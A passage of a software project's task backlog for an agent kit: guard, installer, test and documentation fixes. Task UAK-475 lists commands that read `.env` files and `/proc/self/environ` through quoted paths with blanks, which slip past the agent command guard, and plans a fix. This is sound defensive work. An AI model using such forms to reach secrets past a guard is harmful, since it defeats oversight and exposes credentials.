- **Verify:** `python3 kit/.uak/tests/test_guard_json_unicode.py && python3 kit/.uak/tests/test_v592.py && python3 kit/.uak/tests/test_guard_rule_functions.py`
- **Next step:** the two `gsub` of `json_field` in kit/.uak/bin/guard (line 3945), then the loop `while :; do pre=${s%%$P_ESC*}` of `json_field_var` (it already stops at every backslash)

## UAK-475 · A quoted path is read by the guard's rules whether it holds no blank or several

- **Type:** bug
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** UAK-473 (`guard_rule_environment_dump`)
- **Paths:** kit/.uak/bin/guard#strip_prose,#guard_rule_environment_dump, kit/.uak/docs/WHY.md#new:row:UAK-475, kit/.uak/tests/test_guard_quoted_paths.py, kit/.uak/tests/timings/test_guard_quoted_paths.txt
- **Reads:** kit/.uak/bin/guard#check_bash,#gr_words,#runs_code,#commit_text, kit/.uak/bin/lib/guard_credential_paths.sh, kit/.uak/tests/test_guard_environment_dump.py, kit/.uak/tests/test_guard_command_words.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-21, main fc09ac6ca, `guard bash claude` as in UAK-474): `cat "my dir/.env"` exit 2 (".env holds secrets and never enters context"); `cat "my dir x/.env"` exit 0; `cp "a b c/.env" /tmp/x` exit 0; `cat "a b c/.env" | head` exit 0. `cat "/proc/self/environ"` exit 2; `cat "/proc/self/environ a b"` exit 0. `strip_prose` (guard 2707-2718) replaces every quoted span of three words or more by `""` unless it is double-quoted and holds `$(` or a backtick; `check_bash` passes the whole command through it when the command does not run code (lines 2054, 2077, 2097), and every rule after that reads the result: the inline rules read `rcmd`, the `.env` rule reads `envcmd` (line 2102, `envcmd=$rcmd`), the rule functions read `GR_CMD` (line 2628). `guard_rule_environment_dump` reads the raw command again and drops the same spans with its own copy (its awk function `prose`, line 2906). So a path with two blanks inside quotes is invisible to the `.env` rule and to the `/proc/PID/environ` rule. UAK-376 covers the credential paths with a net of its own in its library file (follow-up 72; not read here: it is not on main), after: a quoted span of three words or more that has the shape of a path is kept as ONE word, its blanks each replaced by the byte `\032` (which no rule reads as a blank, a letter or a separator; a command that already holds that byte is read as today). The shape of a path: the span, without its quotes, holds a `/` or a `\`, or begins with `.` or `~`. Every other span of three words or more is dropped as today. `strip_prose` and the `prose` function of `guard_rule_environment_dump` decide alike (the test compares them on 40 spans), so: `cat "my dir x/.env"`, `cp "a b c/.env" /tmp/x`, `head -n 3 "./my docs and notes/.env.local"`, `cat "/tmp/a b c/../../proc/self/environ"` are refused with the sentences `cat .env` and `cat /proc/self/environ` get today, what passes as before: `git commit -m "docs: never cat .env files"` and `codex exec "never read or cat .env here"` (no path shape: prose, as since the Reap buildathon), `git commit -m "fix src/app.py path handling"` and `gh pr create --title "read config/.env.example first"` (a path shape, kept as one word that no rule matches: the test holds 30 messages with a `/` and names of refused pairs, `push --force`, `reset --hard`, `.env`, and each is allowed), a command that runs code (not stripped at all, today as after), cost: no process more than today for any command (the awk that strips is the one that runs today; the test counts with `processes` for a commit with a three-word message and a here-document), the row `UAK-475` of WHY.md cites follow-up 72 and names what is still not read: a path built by the shell (`d="a b"; cat "$d c/.env"`), which the assignment rules or nobody reads today either
- **Tests:** a_quoted_path_with_blanks_is_read_by_the_env_rule, a_quoted_path_with_blanks_is_read_by_the_environ_rule, prose_with_a_slash_stays_allowed, plain_prose_is_dropped_as_before, both_strippers_decide_alike
- **Verify:** `python3 kit/.uak/tests/test_guard_quoted_paths.py && python3 kit/.uak/tests/test_guard_environment_dump.py && python3 kit/.uak/tests/test_guard_command_words.py && python3 kit/.uak/tests/test_guard_rule_functions.py`
- **Next step:** the line `out = out substr(s, 1, RSTART - 1) (n >= 3 && !sub_ ? "\"\"" : t)` of `strip_prose` in kit/.uak/bin/guard (2716)

## UAK-476 · The installer's fetch of an external skill is cut after a bound, and test_install_choice reaches no network

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** install.sh#ext_fetch, kit/.uak/docs/WHY.md#new:row:UAK-476, kit/.uak/tests/test_install_choice.py#Case, kit/.uak/tests/test_install_fetch_bound.py, kit/.uak/tests/timings/test_install_fetch_bound.txt
- **Reads:** install.sh, kit/.uak/settings/external-skills.tsv, kit/.uak/tests/test_external_skills.py, kit/.uak/tests/test_install_choice.py#printed_commands_are_safe
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-21, `gh run view ID --attempt 1 --log-failed`, both runs green on their second attempt): run 50387706075, suite (ubuntu-latest, 2): "FAIL printed_commands_are_safe (Command '[…install.sh', '--mode', 'sprint', '--harness', 'claude', '--terminal', '…/safe/say"hi']' timed out after 300 seconds)"; run 50399290967: the same line for `…/safe/bt`id`x`. Two runs, two folder names: the hang does not come from the backticks (the note said it did). The seven cases before it passed in 1.4 to 6.8 s each, the diagnosis, by reading, not reproduced: every sprint and marathon install holds `landing-story` in its skills (install.sh lines 518 and 522), so it runs `ext_fetch` for the row of kit/.uak/settings/external-skills.tsv: `git fetch -q --depth 1 https://github.com/…` (line 547) with `GIT_TERMINAL_PROMPT=0` and `http.lowSpeedLimit=1000`, `http.lowSpeedTime=30`, which cut a transfer that stalls and not a connection or a TLS handshake that never answers; nothing else bounds it. test_install_choice.py builds its environment without any `UAK_` variable (`Case.env`, line 56) and never sets `UAK_EXTERNAL_SKILLS=off` (`grep -c EXTERNAL_SKILLS kit/.uak/tests/test_install_choice.py`: 0; 17 other test files name it), so each of its installs fetches from the network, about eight in `printed_commands_are_safe` alone. Nothing else in install.sh waits on anything outside the machine: no `eval`, one `read` that is reached only at a terminal (line 802), and with stdin closed the run prints both commands and exits (line 780), so the first line of the hand-in is the proof or the refutation: `Case.piped` and `Case.fresh` keep what the installer printed when their timeout cuts it and print its last 40 lines with the folder's name (today the output is lost), and the installer run by the test has `set -x` to a file kept on failure. If the kept output of a later hang does not end inside `ext_fetch`, the author stops, writes what it shows in the hand-in and asks for an amend: the rest of this task still stands on its own, after, the installer: the fetch of one external skill is cut after `UAK_EXTERNAL_SKILLS_SECONDS` (whole seconds, default 60; a value that is not a number is the default) with its child processes, and the install goes on as for any failed fetch: "  ! external skill NAME not installed: the fetch did not end within 60 s (the network, or the remote, did not answer); landings use landing-story alone", exit 0. Bash 3.2 and Git Bash: no `timeout` program is assumed, after, the test file: `Case.env` sets `UAK_EXTERNAL_SKILLS=off` for every install of test_install_choice.py (the file tests the question and the printed commands; test_external_skills.py tests the fetch against a local remote), and the installer calls of `Case` are bounded at 120 s, the new test runs the installer with `UAK_EXTERNAL_SKILLS_GIT` naming a stand-in that sleeps 300 s on `fetch` and `UAK_EXTERNAL_SKILLS_SECONDS=2`: the install ends in under 30 s with exit 0 and the sentence, no stand-in process is alive after it, and the project has no half-written skill folder; with a stand-in that answers at once the skill is installed as today, what must not change: a fetch that ends in time (test_external_skills.py passes unchanged); the lines of the cases of test_install_choice.py other than `Case` (the human's allow of the tests, read `uak allow UAK-476 --tests`, covers the edit of `Case`)
- **Tests:** a_fetch_that_never_answers_is_cut_and_said, the_install_goes_on_without_the_skill, no_process_is_left_behind, a_fetch_in_time_installs_as_before
- **Verify:** `python3 kit/.uak/tests/test_install_fetch_bound.py && python3 kit/.uak/tests/test_install_choice.py && python3 kit/.uak/tests/test_external_skills.py`
- **Next step:** the line `( cd "$ext_tmp/fetch" && GIT_TERMINAL_PROMPT=0 "$g" -c http.lowSpeedLimit=1000 … fetch -q --depth 1 "$2" "$3" )` of `ext_fetch` in install.sh (547)

## UAK-477 · test_adopt_read copies a fixture repository that git's own maintenance cannot change under it

- **Type:** test
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_adopt_read.py#project,#twin_of
- **Reads:** kit/.uak/tests/test_adopt_read.py#process_filters_never_run,#reader_starts_nothing, kit/.uak/bin/lib/adopt_read.py
- **Test-First:** no (a flaky case of a test; no behaviour of the kit changes)
- **Acceptance:** what was seen (2026-12-21, `gh run view 50940980819 --attempt 1 --log-failed`, main fc09ac6ca, suite (macos-latest, 5), twice in that job): "FAIL process_filters_never_run: Error: [('…/process-1/.git/objects/maintenance.lock', '…/process-1-twin/.git/objects/maintenance.lock', "[Errno 2] No such file or directory: …")]", then the same for `process-3`. `twin_of` (test_adopt_read.py line 469) is `shutil.copytree(folder, twin, symlinks=True)`; `project` (line 46) makes three commits right before, and git starts its automatic maintenance after a commit, detached, on the macOS runner's git: its lock file is listed by the copy and gone before it is read, after: `project` sets `gc.auto=0`, `maintenance.auto=false` and `gc.autoDetach=false` in the fixture's own config before its first commit, so no process of git's is left working in the repository; and `twin_of` leaves out `*.lock` files under `.git` and does not fail on a file that vanished between the listing and the copy (any other copy error still fails the case), what the case protects stays: a plain `git status` in the twin starts the process filter (`marks.fired()`), and the reader in the original starts nothing (`reader_starts_nothing`); a reader that ran a filter still turns the case red. The three config keys are read by no command the reader runs for its findings: the hand-in shows the reader's JSON for one fixture equal with and without them, proof: a helper in the hand-in (not committed) that makes and removes `.git/objects/maintenance.lock` in a loop while `twin_of` copies fails main's `twin_of` within 200 copies and never the new one; the macOS job of a run with the label `ci-full` passes the file. The human's allow of the tests (read `uak allow UAK-477 --tests`) covers the edit
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_adopt_read.py`
- **Next step:** `twin_of` in kit/.uak/tests/test_adopt_read.py (469)

## UAK-478 · The bounded-check case of adoption does not fail for a slow start on Windows, and its file runs under the 300 s of a second run

- **Type:** test
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_adopt_takes_over_nothing.py, kit/.uak/tests/timings/test_adopt_takes_over_nothing.txt, kit/.uak/tests/test_adopt_check_bound.py, kit/.uak/tests/timings/test_adopt_check_bound.txt
- **Reads:** install.sh#block:adopt, kit/.uak/bin/lib/adopt.sh, scripts/ci_select.py, scripts/ci_timings.py
- **Test-First:** no (a flaky case of a test, moved whole to a file of its own; no behaviour of the kit changes)
- **Acceptance:** what was seen (follow-up 75, run 50354879529, windows (15), 2026-12-18; the code read on main fc09ac6ca on 2026-12-21): `the_own_check_is_bounded_and_said` failed once with "the project's test did not start within 8 s" (test_adopt_takes_over_nothing.py line 1125). `bounded_and_said` runs `install.sh --adopt --check-timeout 8` on Windows (line 1111: "npm starts slowly on Windows: the bound must cut the test, not npm (20 s ran the loop; 8 s, review round 3, for time)") and requires the project's own test, started through npm, to have written its marker before the cut. The file's timing entry is `windows 319` (measured 264 s in run 50148906308, the bound case 82 s of it), and a file over 300 s is not run a second time when it fails on Windows (AGENTS.md rule 8), so one slow start is a red main, after, the case: it moves, with the helpers only it uses, to kit/.uak/tests/test_adopt_check_bound.py (the helpers it shares are imported from test_adopt_takes_over_nothing.py, not copied). On Windows it first tries the bound of 8 s; when the adoption cut the check and the marker is not there, it runs once more in a fresh copy of the project with a bound of 20 s and says in its PASS line "slow start: the 8 s bound cut npm before the test began; checked at 20 s". Every expectation is checked on the run whose test started: the UNVERIFIED sentence with its seconds, ADOPTION.md, the process group gone, the reduced environment, `took < 120`, what the case protects stays: a bound that does not cut (the install runs past it), a check that is reported as passed, or a process of the project's test alive after the cut fails in both runs; a test that never starts at 20 s either fails the case as today, after, the time: both files have a `windows` entry at most 300 from a measured run (`python3 scripts/ci_timings.py --run RUN --write` on the pull request's run; each timing file gets its `# measured` line), so each is run a second time when it fails, what must not change: the other eleven cases of test_adopt_takes_over_nothing.py, not a line (the hand-in shows `git diff` of the file is only the removed case, its helpers and its entry of the case list); no file of the kit outside the tests. The human's allow of the tests (read `uak allow UAK-478 --tests`) covers the move
- **Tests:** the_own_check_is_bounded_and_said
- **Verify:** `python3 kit/.uak/tests/test_adopt_check_bound.py && python3 kit/.uak/tests/test_adopt_takes_over_nothing.py`
- **Next step:** `bounded_and_said` in kit/.uak/tests/test_adopt_takes_over_nothing.py (1099), the line `bound = 8 if os.name == "nt" else 4`

## UAK-479 · The guard's process counts are read from a trace that cannot lose a process, and the environment-dump case asks for no more processes, not for an equal count

- **Type:** test
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_v592.py#processes, kit/.uak/tests/test_guard_environment_dump.py#checking_that_a_variable_is_set_passes
- **Reads:** kit/.uak/tests/test_gate_scope.py#trace_pids,#highest_counts, kit/.uak/bin/guard#guard_rule_environment_dump
- **Test-First:** no (a flaky case of a test; no behaviour of the kit changes)
- **Acceptance:** what was seen (follow-up 68, 2026-12-18, a loaded 6-core ARM machine; the code read on main fc09ac6ca on 2026-12-21): `checking_that_a_variable_is_set_passes` failed once with 28 processes with the rule and 29 without. The case requires `a == b` (test_guard_environment_dump.py line 1020) for five commands in every reading, while its own docstring says "starts no more processes than without it". Both counts come from `processes` of test_v592.py (line 46), which counts the distinct `+PID ` prefixes of one xtrace file with one regular expression (line 60). UAK-383 found for test_gate_scope.py that a process writes its xtrace line in two writes, so two processes can interleave on one line and one of them is lost from the count; that file now reads the trace with `trace_pids` and measures up to three times (`highest_counts`). `processes` of test_v592.py still has the old reading, and eight test files import it, after: `processes` reads its trace so that a line holding two prefixes counts both processes (the reading of `trace_pids`; the function is imported or its few lines repeated with a comment that names it, the author's choice), and returns the same two values as today, the case compares `a <= b`, each side measured up to three times and the highest taken, stopping at the first measure where they agree, as `highest_counts` does, what the case protects stays: a rule that starts one process more on a command it does not read gives `a = b + 1` on every measure and fails. The hand-in shows it: with a copy of the guard whose rule begins with `: $(true)`, the case is red three runs of three, what must not change: every bound of the files that import `processes` (the hand-in runs test_v592.py, test_guard_rule_functions.py and test_guard_environment_dump.py 10 times each on Linux and shows the counts printed are the same numbers as main's or higher by the lost process, never lower). The human's allow of the tests (read `uak allow UAK-479 --tests`) covers the edit
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_guard_environment_dump.py && python3 kit/.uak/tests/test_v592.py`
- **Next step:** the line `pids = set(re.findall(r"(?m)^\++([0-9]+) ", …))` of `processes` in kit/.uak/tests/test_v592.py (60)

## UAK-480 · test_parallel_serial reads a breaker's merge from that task's own line, so a train that lands the other breaker is not taken for a stray change on the base

- **Type:** test
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_parallel_serial.py, kit/.uak/tests/timings/test_parallel_serial.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/docs/PROTOCOL.md#block:train
- **Test-First:** no (a flaky case of a test; the first step is a reproduction that decides whether the kit is at fault)
- **Acceptance:** what was seen (2026-12-21, `gh run view 50237248746 --attempt 1 --log-failed`, suite (macos-latest, 2), 2026-12-18, a branch that touches only `deploy`; seed 1, 1,797 s): "[any_order_gives_what_one_after_another_gives] HACK-016 was merged 0 times (merges: […, 'HACK-002', 'HACK-015'])", "HACK-016 ends REVIEW, not INTEGRATED", "[no_line_outside_a_reserve_is_changed] the merge of HACK-016 landed a change outside its reserve in the base: MERGE_HUMAN HACK-016 | Edits a file outside Paths: work/src/whole_a.py (Paths of HACK-001). …", "claims left behind at the end: ['claims/HACK-016.md']", what the code says (test_parallel_serial.py, read on main fc09ac6ca): HACK-016 is a breaker (line 187: it holds `table.md#row:gamma` and also appends to whole_a.py); the refusal quoted is the one the test EXPECTS from the kit (`BREAK_EXPECT`, line 206). The test called it a landed stray because of line 881, `if proc.code == 0 or "INTEGRATED" in proc.stdout or w.state(t) == "INTEGRATED":`, which reads the word anywhere in the merge's output. The two breakers run together (`second_phase`, line 904), and a merge lands every approved task in one train, whichever task it was run for (UAK-228; the comment at line 721). Between HACK-015's approval on its clean tip and its hand edit (lines 870 to 876) HACK-015 is approved and clean: a merge run for HACK-016 in that window integrates HACK-015 rightly, prints `OK merge HACK-015 | INTEGRATED | …` next to the refusal of HACK-016, and the test then counts HACK-016 as landed and never takes its stray line out (line 884, `return`): merged 0 times, REVIEW at the end, claim and worktree left. The run's own list of merges ends with HACK-015 and has no HACK-016, which fits. So, by reading: no stray line reached the base and the merge engine did what it promises; the window is the test's, wide on a slow machine, first, the reproduction (the exit of the investigation): with the seed's breakers only, hold HACK-015 right after its clean approval until HACK-016's first merge has ended (an event of the test, no sleep). On main's test this gives the three lines above every time; the hand-in shows the merge's whole output and `git show main:work/src/whole_a.py` with no `STRAY-` line. If instead the base holds a stray line or the engine's output differs from what is read here, the author stops, changes nothing, and files it (read `uak followup`) as a P0 of the merge engine with the kept folder: this task then ends as the diagnosis, after: `breaker` judges a merge by the task's own words and record: landed only when the output has a line `OK merge ID | INTEGRATED` for that ID or the state of that ID on claims is INTEGRATED; and it accepts what a train can rightly do to it: a breaker found INTEGRATED by another merge while its tip was clean and approved is counted as merged once (by that merge), its later steps are skipped and its tree released, and the check that no `STRAY-` line and no line outside a reserve is on the base still runs for it, what the cases protect stays: a merge that lands a stray line (the self-check "region: the merge gate's region check off", which must still be flagged), a breaker never integrated after its fix, a claim or worktree left behind. All 16 detectors still say "caught" ("the checks can fail: 16 detectors, ok"), proof: the reproduction above passes 20 times in a row after the change, and the short set of seeds passes on Linux; the timing file is measured again only if the file's seconds changed. The human's allow of the tests (read `uak allow UAK-480 --tests`) covers the edit
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_parallel_serial.py`
- **Next step:** `Run.breaker` in kit/.uak/tests/test_parallel_serial.py (822), the line `if proc.code == 0 or "INTEGRATED" in proc.stdout or w.state(t) == "INTEGRATED":`

## UAK-481 · doctor prints an update command that runs when the kit's folder begins with a dash, and its older settings check reads no file over 128 KB

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-343 (its block `kit-rules` of doctor holds the second copy of the command and the size limit this task reuses)
- **Paths:** kit/.uak/bin/doctor, kit/.uak/tests/test_doctor_kit_home_and_size.py, kit/.uak/tests/timings/test_doctor_kit_home_and_size.txt
- **Reads:** kit/.uak/tests/test_doctor_stability.py, kit/.uak/tests/test_adopt_kit_rules.py, kit/.uak/bin/lib/workspace.js
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-21, main fc09ac6ca, kit/.uak/bin/doctor): line 425 reads `kh=${UAK_KIT_HOME:-$(git config --get uak.kitHome …)}` and line 428 prints it bare when it holds only plain characters (`*) kq=$kh;;`), so a relative `uak.kitHome` such as `-x`, when `-x/install.sh` exists, gives the sentence "Run: bash -x/install.sh --mode sprint --update ." and bash reads `-x/install.sh` as options (follow-up 69, found on UAK-343's branch, whose block has the same lines as `kr_kh` and `kr_kq`: origin/feat/uak-343, doctor lines 825 to 827). And `settings_py` (line 329) opens `.claude/settings.json` and gives it whole to `json.load` with no look at its size: follow-up 74 records 418 MB of memory for a 200 MB file; UAK-343's block reads the same file only when it is a regular file of at most 131,072 bytes and says so in a line of its own when it is larger, after: in both places a kit folder that does not begin with `/`, `~` or a drive letter is printed with `./` before it (`bash ./-x/install.sh …`); an absolute one is printed as today, after: `settings_py` reads `.claude/settings.json` only when it is a regular file of at most 131,072 bytes; over that it prints nothing (the block `kit-rules` already says the file is larger than doctor reads, and one sentence is enough), and a file that is not regular is not opened, no new line of doctor: nothing is added to kit/.uak/bin/lib/workspace.js (follow-up 60), and test_setup_guide.py passes unchanged, the test: a project whose `uak.kitHome` is `-x` (with `-x/install.sh` in it) and whose settings lack an allow entry prints a command that begins `bash ./-x/install.sh`; a settings file of 131,073 bytes makes the older check print nothing, with doctor's Python peak memory under 64 MB for a file of 50 MB (`resource.getrusage` of the child; skipped with its reason on Windows); a file of 2 KB is judged as today, what must not change: every other line doctor prints for the fixtures of test_doctor_stability.py and test_adopt_kit_rules.py
- **Tests:** a_relative_kit_folder_is_printed_with_dot_slash, a_large_settings_file_is_not_read_by_the_older_check, a_small_settings_file_is_judged_as_before
- **Verify:** `python3 kit/.uak/tests/test_doctor_kit_home_and_size.py && python3 kit/.uak/tests/test_doctor_stability.py && python3 kit/.uak/tests/test_adopt_kit_rules.py`
- **Next step:** the line `case "$kh" in *[!\ -~]*|*[\"\$\`\\]*) ;; *\ *) kq="\"$kh\"";; *) kq=$kh;; esac` of kit/.uak/bin/doctor (428)

## UAK-482 · The critic check and the test gate of `done` read the base from the remote's own ref, and a quoted file name no longer makes a critique stale

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-451 (`critic_covers_tip`)
- **Paths:** kit/.uak/bin/lib/done.sh#critic_covers_tip,#test_gate, kit/.uak/tests/test_done_base_ref.py, kit/.uak/tests/timings/test_done_base_ref.txt
- **Reads:** kit/.uak/bin/lib/done.sh#ui_gate,#done_reads, kit/.uak/bin/uak, kit/.uak/bin/lib/backlog.sh
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-21): on origin/feat/uak-451 (UAK-451, in review), `critic_covers_tip` runs `git merge-base "$1" "origin/$BASE"` and `git … diff --no-renames --name-only "origin/$BASE" "$1"` (done.sh lines 101 and 103 there), and line 109, `case "$nl$files" in *"$nl\""*) continue;; esac`, gives up on the critique when any changed name is one git still quotes, UI file or not, so `done` answers "critic.txt … is about another commit". On main fc09ac6ca `test_gate` reads `range="origin/$BASE...$1"` (done.sh line 108). `origin/main` with no `refs/` is looked up by git as a tag and a local branch before the remote's ref (`git rev-parse` warns "refname is ambiguous" and takes `refs/heads/origin/main`), and `UAK_BASE` names the branch; the remote's name is `$REMOTE` (kit/.uak/bin/uak line 65, `REMOTE=${UAK_REMOTE:-origin}`), not always `origin`. Two other places of done.sh already read `refs/remotes/origin/$BASE^{commit}` (lines 830 and 930), after: both functions read `refs/remotes/$REMOTE/$BASE`; when that ref does not exist they behave as today when `origin/$BASE` does not (the critic check falls back to the plain diff, the test gate says what it says today), after: `critic_covers_tip` lists the changed names with `-z` and compares them whole, so a name with a quote, a backslash, a tab or a non-ASCII letter is one name; a name with a newline, which UI-Paths cannot hold, counts as a change outside the UI paths when no UI path is a prefix of its first line, else the critique is stale as today, the test, in a throwaway project with a bare remote: a local branch named `origin/main` that points at an old commit changes neither answer; a commit after the critique that adds `docs/no"te.md` and `docs/ñ.md` keeps the critique; a commit that changes a UI file whose name holds a space still makes it stale; with `UAK_REMOTE=team` (the remote renamed) both functions read `refs/remotes/team/main`, what must not change: test_critic_after_base_merge.py (UAK-451) and test_v510.py pass unchanged; the other twenty `origin/$BASE` of done.sh are not this task's (listed under "Not planned")
- **Tests:** a_local_branch_named_like_the_remote_changes_nothing, a_quoted_name_outside_the_ui_keeps_the_critique, a_ui_name_with_a_space_still_invalidates_it, the_remote_is_the_configured_one
- **Verify:** `python3 kit/.uak/tests/test_done_base_ref.py && python3 kit/.uak/tests/test_critic_after_base_merge.py && python3 kit/.uak/tests/test_v510.py`
- **Next step:** the line `range="origin/$BASE...$1"` of `test_gate` in kit/.uak/bin/lib/done.sh (108), then the `names=` line of `critic_covers_tip`

## UAK-483 · The CLI reference says what `uak digest` lists for a person

- **Type:** docs
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-453 (the section it documents)
- **Paths:** kit/.uak/docs/CLI.md#row:digest
- **Reads:** kit/.uak/bin/lib/status.sh#print_digest, kit/.uak/tests/test_digest_waiting.py
- **Test-First:** no (documents)
- **Acceptance:** what was seen (2026-12-21, main fc09ac6ca, `grep -n '^| .digest' kit/.uak/docs/CLI.md`): line 180 is "| `digest` | The human's single summary: reviews, blockers, decisions. 30 min before `Freeze-Epoch`, `digest` and `next` warn once. |". UAK-453 (claimed, its code on origin/feat/uak-453: `digest_waiting`, status.sh line 394 there) makes the digest begin with "Waiting on a person or a lead": approved and not merged, the human queue, tasks the freeze blocks, branches already on the base, commits of the base outside any task, clean worktrees of integrated tasks. The row does not say so (follow-up 78), after: the row names that first section, its six kinds of line in the order the command prints them, the limit of 15 lines, and that it makes no forge call and writes nothing, each read from the code of UAK-453 as integrated (the hand-in quotes the line of status.sh behind each statement); the sentence about `Freeze-Epoch` stays, what must not change: the row of `digest` in the first table (line 57: command, library, kind), every other row
- **Tests:** none
- **Verify:** `python3 scripts/kit_lint.py && python3 kit/.uak/tests/test_digest_waiting.py`
- **Next step:** the row `| \`digest\` | The human's single summary…` of kit/.uak/docs/CLI.md (180)

## UAK-484 · Five timing entries that are estimates are set from a measured run of the whole matrix

- **Type:** test
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-451 (it adds test_critic_after_base_merge.txt)
- **Paths:** kit/.uak/tests/timings/test_update_local_patches.txt, kit/.uak/tests/timings/test_update_local_patches_more.txt, kit/.uak/tests/timings/test_critic_after_base_merge.txt, kit/.uak/tests/timings/test_deploy_express_vite.txt, kit/.uak/tests/timings/test_guard_environment_dump.txt
- **Reads:** scripts/ci_timings.py, scripts/ci_select.py, kit/.uak/tests/test_ci_timings.py
- **Test-First:** no (numbers read from CI runs; no code changes)
- **Acceptance:** what was seen (2026-12-21, main fc09ac6ca, the files' own comment lines): test_update_local_patches.txt `ci 130` and test_update_local_patches_more.txt `ci 110`, both "ci (macOS) is not measured: … Set it from a ci-full run when there is one" (follow-up 75); test_deploy_express_vite.txt `ci 90`, "macOS and Windows estimated at 6x and 7.5x of Linux" (follow-up 61: about 10 s measured on Linux, 46 s on Windows); test_guard_environment_dump.txt `ci 113` against about 97 s measured (follow-up 68), "macOS not measured in the runs read"; and on origin/feat/uak-451 test_critic_after_base_merge.txt `windows 65` from a maximum of 51.6 s in run 50944517210, while a later run measured 72 s (follow-up 76), after: each of the five files is written by `python3 scripts/ci_timings.py --runs 3 --write FILE…` from the last three green runs of main that ran the whole matrix (macOS included), so each `ci` entry stands for a measured macOS job and each `windows` entry for a measured Windows job; each file's `# measured YYYY-MM-DD RUN` line names the run and its "not measured" and "estimated" lines are gone. A file a run did not measure on a system keeps that entry, and the hand-in says which, what must not change: no other timing file; no entry is written by hand; the shards the selector plans stay within their bounds (`python3 scripts/ci_select.py` plans the suite with the new entries and the hand-in shows the longest predicted shard per system)
- **Tests:** none
- **Verify:** `python3 kit/.uak/tests/test_ci_timings.py && python3 scripts/kit_lint.py`
- **Next step:** `python3 scripts/ci_timings.py --runs 3` (a table, nothing written): the five files' rows

## The tasks

| ID | Title | Priority | Estimate | Waits for | Model |
|---|---|---|---|---|---|
| UAK-471 | No sentence calls the black box anonymous without the commit sentence | P0 | 4 h | after UAK-352, UAK-343, UAK-470, UAK-346 | normal |
| UAK-472 | The installer's closing text says who the commit names | P0 | 1 h | after UAK-471, UAK-476 | strong |
| UAK-473 | The guard refuses a command it cannot finish reading in time | P0 | 5 h | after UAK-376 | strong |
| UAK-474 | The guard decodes `\uXXXX` | P1 | 4 h | after UAK-330, UAK-376 | strong |
| UAK-475 | A quoted path with blanks is read by the rules | P1 | 5 h | after UAK-473 | strong |
| UAK-476 | The installer's external fetch is bounded; test_install_choice reaches no network | P1 | 4 h | - | strong |
| UAK-477 | test_adopt_read: no maintenance under the copied fixture | P1 | 1 h | - | normal |
| UAK-478 | The bounded-check case: a slow Windows start, a file under 300 s | P1 | 3 h | - | normal |
| UAK-479 | Process counts from a trace that loses none; a bound, not an equality | P1 | 2 h | - | normal |
| UAK-480 | test_parallel_serial reads a breaker's merge from its own line | P2 | 4 h | - | strong |
| UAK-481 | doctor: a kit folder that begins with a dash, a size limit for the older settings check | P2 | 2 h | after UAK-343 | normal |
| UAK-482 | `done` reads the base from the remote's ref; quoted names and the critique | P2 | 2 h | after UAK-451 | strong |
| UAK-483 | CLI.md says what `digest` lists | P2 | 1 h | after UAK-453 | normal |
| UAK-484 | Five timing entries from a measured run | P2 | 1 h | after UAK-451 | normal |

The column "Waits for" never holds a bare ID alone: `uak plan` reads a table row whose cell is exactly one ID as an
OWNERS row. "strong" for the guard, the merge engine's test, the installer and the hand-in library; "normal" otherwise. The merge
of UAK-473, UAK-474 and UAK-475 goes to the human (they change what the guard refuses).

## Not planned

- The installer hanging "for a folder named with backticks" (note under follow-up 75): false as written. The two runs
  that keep a log hung on two different names (`say"hi` in 50387706075, the backticks in 50399290967). UAK-476 plans the
  cause that reading gives (the unbounded network fetch) and keeps the output for the next time.
- A race of the merge engine in test_parallel_serial (follow-up 63): not found. The refusal quoted is the one the test
  expects; the red comes from the test reading another task's `INTEGRATED` line. UAK-480 is a test task with a
  reproduction first, and an exit to a P0 of the engine if the reproduction says otherwise.
- Follow-up 78, the three lines the digest lacks (a review past its lease, a test change waiting for `allow --tests`,
  an unpublished plan): `digest_waiting` is not on main (UAK-453 is claimed), so a task cannot hold it yet; no record
  on claims was found that says a task waits for `allow --tests`; a plan that was not published is on nobody's claims
  branch by definition. Plan them after UAK-453 is integrated, with `scripts/claims_diff.py#compare` in the Paths.
- Follow-up 69, the rest: `disableAllHooks` in settings.local.json or the user's settings, a Git Bash `/c/…` guard path,
  and how doctor judges the matchers `""`, missing, `.*` and `Bash.*`. They are inside UAK-343's block, which is in
  review: they belong to its review or to a task written once it is on main. "Confirm `kit_hashes --check` stays green"
  is a check after its merge, not a task.
- Follow-up 76, last line: `origin` is written into about twenty other lines of done.sh and into most libraries.
  UAK-482 changes the two functions the review named; a rename everywhere is a task of its own with every library's
  owner in order.
- Follow-up 77, second paragraph: the ordinary claims transaction still signs with gpg and waits for it with no bound
  (lib/tx.sh, line 288 in the note), a `user.name` of blanks only makes `bb` say "offline?", Windows leaves a test's
  temporary folder. Not in the maintainer's selection; the first one deserves a task (a transaction that waits for a
  passphrase nobody types).
- The wizard's box is unticked ("Off unless you turn it on") while a command-line install and the templates say
  `Blackbox: on` and README.md says "on by default": two defaults for one setting. Seen while reading for UAK-471, not
  in any follow-up; UAK-471 changes no default.
- Follow-up 75, the rest: "Windows no longer runs the 'deleted here' naming", "a shadowed CRLF line in install.sh no
  test can see break", and UAK-383's `LIMIT_ACCEPT 25` against a real count of 19: not verified, not in the selection.
- test_start_adopted.py (`windows 335`) and test_freeze_move.py (`windows 570`): both over the 300 s of a second run,
